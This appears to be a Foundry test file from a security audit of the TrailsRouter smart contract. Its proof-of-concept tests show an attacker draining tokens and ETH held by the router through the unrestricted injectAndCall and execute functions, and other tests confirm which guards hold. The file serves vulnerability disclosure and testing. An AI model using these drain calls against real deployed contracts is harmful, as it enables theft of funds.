// SPDX-License-Identifier: MIT
pragma solidity ^0.8.30;

import {Test} from "forge-std/Test.sol";
import {TrailsRouter} from "src/TrailsRouter.sol";
import {TrailsRouterShim} from "src/TrailsRouterShim.sol";
import {IMulticall3} from "src/interfaces/IMulticall3.sol";
import {TrailsSentinelLib} from "src/libraries/TrailsSentinelLib.sol";
import {IDelegatedExtension} from "wallet-contracts-v3/modules/interfaces/IDelegatedExtension.sol";
import {Multicall3Copy, TestToken, FotToken, BridgeStub, SeqWalletStandIn} from "./BBase.sol";
import {DelegatecallGuard} from "src/guards/DelegatecallGuard.sol";

contract BRouterTest is Test {
    TrailsRouter router;
    TestToken token;
    address attacker = address(0xA11CE);
    address victim = address(0xBEEF);

    function setUp() public {
        // Deploy the real Multicall3 copy at its canonical address (router hardcodes 0xcA11..CA11).
        Multicall3Copy mc = new Multicall3Copy();
        vm.etch(0xcA11bde05977b3631167028862bE2a173976CA11, address(mc).code);

        router = new TrailsRouter();
        token = new TestToken();
    }

    // ---------------------------------------------------------------------
    // B-01: Any external account can drain ERC20/ETH held by the deployed
    // TrailsRouter. injectAndCall / execute / pullAndExecute are NOT
    // onlyDelegatecall and impose no restriction on target/recipient, so a
    // direct caller turns the router into an arbitrary-call proxy over its own
    // balance. Condition: the router holds a balance (bridge/DEX refund, FoT
    // dust, or a mistaken transfer).
    // ---------------------------------------------------------------------

    function test_B01_injectAndCall_drains_router_erc20_to_attacker() public {
        // Router accidentally holds 1000 tokens (e.g. bridge refund / leftover dust).
        token.mint(address(router), 1000e6);
        assertEq(token.balanceOf(address(router)), 1000e6);
        assertEq(token.balanceOf(attacker), 0);

        // Attacker, a plain EOA, with no approval and no delegatecall context,
        // makes the router transfer its whole balance to itself.
        // offset=0, placeholder=0 => shouldReplace=false => callData used verbatim.
        bytes memory drain = abi.encodeWithSignature("transfer(address,uint256)", attacker, uint256(1000e6));
        vm.prank(attacker);
        router.injectAndCall(address(token), address(token), drain, 0, bytes32(0));

        assertEq(token.balanceOf(attacker), 1000e6, "attacker stole full router balance");
        assertEq(token.balanceOf(address(router)), 0);
    }

    function test_B01_injectAndCall_drains_router_eth_to_attacker() public {
        vm.deal(address(router), 5 ether);
        assertEq(address(router).balance, 5 ether);

        vm.prank(attacker);
        router.injectAndCall(address(0), attacker, "", 0, bytes32(0));

        assertEq(attacker.balance, 5 ether, "attacker stole router ETH");
        assertEq(address(router).balance, 0);
    }

    function test_B01_execute_drains_router_erc20_via_public_multicall() public {
        token.mint(address(router), 500e6);

        // Build an aggregate3Value([{token, allowFailure:false, value:0, transfer(attacker,500)}]).
        IMulticall3.Call3Value[] memory calls = new IMulticall3.Call3Value[](1);
        calls[0] = IMulticall3.Call3Value({
            target: address(token),
            allowFailure: false,
            value: 0,
            callData: abi.encodeWithSignature("transfer(address,uint256)", attacker, uint256(500e6))
        });
        bytes memory data = abi.encodeWithSelector(IMulticall3.aggregate3Value.selector, calls);

        vm.prank(attacker);
        router.execute(data); // public, not onlyDelegatecall; multicall3 delegatecalled in router ctx

        assertEq(token.balanceOf(attacker), 500e6, "attacker drained router via execute()");
    }

    // ---------------------------------------------------------------------
    // SOUND: pullAndExecute canNOT steal a third party's standing approval,
    // because it pulls balanceOf(msg.sender) FROM msg.sender. An attacker (0
    // balance) reverts NoTokensToPull even when the victim has approved the
    // router max. Confirms the pull path only ever moves the caller's own funds.
    // ---------------------------------------------------------------------
    function test_sound_pullAndExecute_cannot_steal_standing_approval() public {
        token.mint(victim, 1000e6);
        vm.prank(victim);
        token.approve(address(router), type(uint256).max); // standing approval (user error)

        IMulticall3.Call3Value[] memory calls = new IMulticall3.Call3Value[](1);
        calls[0] = IMulticall3.Call3Value({
            target: address(token),
            allowFailure: false,
            value: 0,
            callData: abi.encodeWithSignature("transfer(address,uint256)", attacker, uint256(1000e6))
        });
        bytes memory data = abi.encodeWithSelector(IMulticall3.aggregate3Value.selector, calls);

        vm.prank(attacker); // attacker holds 0 tokens
        vm.expectRevert(TrailsRouter.NoTokensToPull.selector);
        router.pullAndExecute(address(token), data);

        assertEq(token.balanceOf(attacker), 0, "no third-party theft via pullAndExecute");
    }

    // Realistic accrual: a native-bridge call inside pullAndExecute refunds the
    // excess msg.value to the caller (= the router), so ETH is left stranded in
    // the shared router across transactions. A later, unrelated attacker drains
    // it with the public injectAndCall. Shows B-01 funds accrue in normal use.
    function test_B01_native_bridge_refund_strands_eth_then_drained() public {
        BridgeStub bridge = new BridgeStub();

        // pullAndExecute(ETH): forwards exactly 7 ETH into the multicall (canonical
        // Multicall3 requires msg.value == sum of call values). The bridge call
        // costs 5 and refunds the 2 ETH excess to msg.sender, which is the router
        // (the multicall runs in router ctx), so 2 ETH strands in the shared router.
        IMulticall3.Call3Value[] memory calls = new IMulticall3.Call3Value[](1);
        calls[0] = IMulticall3.Call3Value({
            target: address(bridge),
            allowFailure: false,
            value: 7 ether,
            callData: abi.encodeWithSignature("bridgeNative(uint256,address)", uint256(5 ether), victim)
        });
        bytes memory data = abi.encodeWithSelector(IMulticall3.aggregate3Value.selector, calls);

        address honest = address(0xC0DE);
        vm.deal(honest, 7 ether);
        vm.prank(honest);
        router.pullAndExecute{value: 7 ether}(address(0), data);

        // 2 ETH refunded by the bridge now sits in the router.
        assertEq(address(router).balance, 2 ether, "stranded refund in router");

        // Unrelated attacker drains it in a later tx.
        vm.prank(attacker);
        router.injectAndCall(address(0), attacker, "", 0, bytes32(0));
        assertEq(attacker.balance, 2 ether, "attacker took stranded refund");
    }

    // ---------------------------------------------------------------------
    // SOUND checks (negative tests): guards that actually hold.
    // ---------------------------------------------------------------------

    function test_sound_execute_rejects_non_aggregate3Value_selector() public {
        bytes memory bad = abi.encodeWithSignature("aggregate3((address,bool,bytes)[])"); // wrong selector
        vm.expectRevert();
        router.execute(bad);
    }

    function test_sound_execute_rejects_allowFailure_true() public {
        token.mint(address(router), 10e6);
        IMulticall3.Call3Value[] memory calls = new IMulticall3.Call3Value[](1);
        calls[0] = IMulticall3.Call3Value({
            target: address(token),
            allowFailure: true,
            value: 0,
            callData: abi.encodeWithSignature("transfer(address,uint256)", attacker, uint256(1e6))
        });
        bytes memory data = abi.encodeWithSelector(IMulticall3.aggregate3Value.selector, calls);
        vm.expectRevert(abi.encodeWithSelector(TrailsRouter.AllowFailureMustBeFalse.selector, uint256(0)));
        router.execute(data);
    }

    function test_sound_sweep_is_onlyDelegatecall() public {
        // Direct call to sweep must revert (address(this)==_SELF).
        vm.expectRevert(); // NotDelegateCall
        router.sweep(address(token), attacker);
    }

    function test_sound_validateOpHashAndSweep_onlyDelegatecall() public {
        vm.expectRevert();
        router.validateOpHashAndSweep(bytes32(uint256(1)), address(token), attacker);
    }
}
